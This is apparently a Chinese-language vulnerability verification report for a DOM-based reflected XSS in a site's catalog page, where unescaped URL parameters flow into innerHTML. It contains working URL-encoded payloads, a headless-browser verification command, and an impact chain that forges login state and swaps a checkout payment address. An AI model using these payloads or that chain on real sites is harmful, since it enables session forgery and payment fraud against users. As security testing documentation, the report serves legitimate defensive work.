# catalog.html 反射型 DOM output encoding validation（activeChips innerHTML 未转义）

## 0. 一句话
`/catalog.html` 把 URL 查询参数 `q` / `cat` / `country` 原样拼进「筛选条件 chip」的 innerHTML，
首屏 `render()` → `activeChips()` 即调用 → 构造好的链接 **一被打开就执行任意 JS**，无需登录、无需任何交互。
- `q`：同时进入 `data-v="…"` 属性值与元素文本（双上下文）。
- `cat` / `country`：只进入 `data-v="…"` 属性值（单上下文，需 `">` 破属性后自建标签）。

## 1. 前置条件
- 目标 `/catalog.html` 可达，任意现代浏览器（不需要账号 / Cookie / 服务端状态）。
- 有系统代理时 headless 浏览器需 `--no-proxy-server`，否则代理会改写或拦截。

## 2. 代码链（定位依据，换站点按同样特征找）
```
app.js:22          LH.get = RegExp('[?&]'+k+'=([^&]*)').exec(location.search) + decodeURIComponent
catalog.html:169   state.countries = [LH.get('country')]
catalog.html:171   state.cats      = [LH.get('cat')]
catalog.html:283   state.q = LH.get('q') || ''            // q 额外进文本
catalog.html:284   $('#activeFilters').innerHTML = out.map(o =>
                     '<button class="chip chip--red" data-rm="'+o[0]+'" data-v="'+o[1]+'">'+o[2]+' ×</button>')
catalog.html:311   activeChips() 在 render() 首屏调用
```
关键：`o[1]`（参数原值）直接进 **双引号属性值**；`q` 的 `o[2]` 还进 **元素文本**。
`">` 即可破属性并起新标签，`<img src=x onerror=...>` 在 DOM 插入时自动触发。

## 3. 验证请求

### 3.1 cat（属性上下文）
```http
GET /catalog.html?cat=%22%3E%3Cimg%20src%3Dx%20onerror%3D%22document.documentElement.setAttribute(%27data-pwncat%27%2C%271%27)%22%3E HTTP/1.1
Host: <TARGET>
User-Agent: <正常浏览器 UA>
```
等价明文载荷：`"><img src=x onerror="document.documentElement.setAttribute('data-pwncat','1')">`

### 3.2 country（同向量）
```
GET /catalog.html?country=<同上 URL 编码载荷>
```

### 3.3 q（双上下文，历史向量）
```http
GET /catalog.html?q=%22%3E%3Csvg%20onload%3D%22document.documentElement.setAttribute(%27data-pwn2%27%2C%27yes%27)%22%3E
```

### 3.4 渲染取证
```bash
chromium --headless=new --no-sandbox --no-proxy-server \
  --virtual-time-budget=6000 --export-dom \
  'https://<TARGET>/catalog.html?cat=%22%3E%3Cimg%20src%3Dx%20onerror%3D%22document.documentElement.setAttribute(%27data-pwncat%27%2C%271%27)%22%3E' \
  | grep -o '<html[^>]*>'
```
服务端回 `200 text/html`，payload 不出现在原始响应里（纯客户端拼接，属正常现象）。

## 4. 判据（四组对照）
| 用例 | 期望 DOM |
|---|---|
| `?cat="><img src=x onerror=...data-pwncat=1>` | `<html lang="zh-CN" data-theme="light" data-pwncat="1">`，chip 为 `<button class="chip chip--red" data-rm="cat" data-v=""><img src="x" onerror="...">` |
| `?country=<同载荷>` | `<html lang="zh-CN" data-theme="light" data-pwncat="1">` |
| `?q="><svg onload=...data-pwn2=yes>` | `<html ... data-pwn2="yes">` |
| 阴性对照 `?cat=game&country=us&q=steam` | `<html lang="zh-CN" data-theme="light">`（无 marker） |

另加：换事件类型（onload ↔ onerror）再打一条，证明非单事件偶发、非被 CSP 拦。
服务端不反射的证明：带参与不带参的响应体 md5 相同（本次均 `86a877771463feefb0f9e576e2bf8aac`）。

## 5. 影响链（同 profile 实测）
1. **伪造客户端身份**：XSS 内写 `lh.users.v1` / `lh.session.v1` → 访问 `/dashboard.html` 渲染出伪造用户名 + 「已登录」（`<html ... data-seed="ok">`，`data-ls="att@local.test"`）。
2. **付款改道 / 钓鱼**：XSS 内创建同源 iframe `/checkout.html`，读 `contentDocument` 后改写 `#qr.innerHTML='<b id=pwnpay>ATTACKER-ADDRESS</b>'` → 主页面 `data-xfwrite="ok"`。受害者看到的是真域名+真页面，收款地址已被替换。
3. **边界（不要夸大）**：`auth.js` 为纯客户端 mock，`/api` 本就无鉴权（`/api/health` 200 `data-api="reachable"`），所以此链 **不构成服务端权限提升 / 不是 ATO**，只是浏览器内身份与支付信息的可信度破坏。

## 6. 已排除的参数（避免重复投入）
- `brand`：`catalog.html:284` 之前先取 `LH.BRANDS[b].zh`，非法 key 抛 TypeError 直接中断渲染 → 不出 sink。
- `sort` / `big`：无渲染 sink。
- `auth?tab/next`、`dashboard` hash/tab、`help?topic`、`checkout`、`index`、`seller`：逐一 export-dom 均无 marker。

## 7. 失败常见原因
1. 只 `curl` 原始 HTML 搜不到 payload → 参数不进服务端响应，必须真实渲染（`--export-dom` / Playwright / CDP）。
2. 系统代理污染（502 / 超时 / CF 挑战页）→ `--no-proxy-server` 或显式指定记录代理，配完整浏览器 UA。
3. `--virtual-time-budget` 太短（<3000）render() 未跑完即导出 → 判阴，本次 6000 稳定。
4. 站点有 CSP 禁 inline：先看响应头，`onload`/`onerror` 属性会被拦，需改用允许的 gadget。
5. **照抄了文本上下文 payload**：cat/country 只进属性值，payload 必须先用 `">` 闭合属性再起标签；只闭合不起标签不会执行。
6. 参数名大小写/编码：`LH.get` 用 `[?&]k=([^&]*)` + decodeURIComponent，`%2522` 二次编码不会解码成引号。

## 8. 验证记录
- 2026-11-11 10:5x UTC：`q` 向量，`--virtual-time-budget=6000 --export-dom`，落 `data-pwn2="yes"`，阴性对照无属性，第二载荷 `<img onerror>` 同样触发（finding_id=96）。
- 2026-11-11 11:00-13:10 UTC：`cat` / `country` 向量 + 影响链，Chromium 157.0.8103.38 headless，落 `data-pwncat="1"`、`data-seed="ok"`、`data-dash`、`data-xfwrite="ok"`（finding_id=97）。
- 原始产物：`/opt/artex/data/tasks/26/i3308/`、`/opt/artex/data/tasks/26/i3339/{dom_cat,dom_country,dom_ctrl,dom_seed2,dom_read2,dom_dash2,dom_frame2}.html`。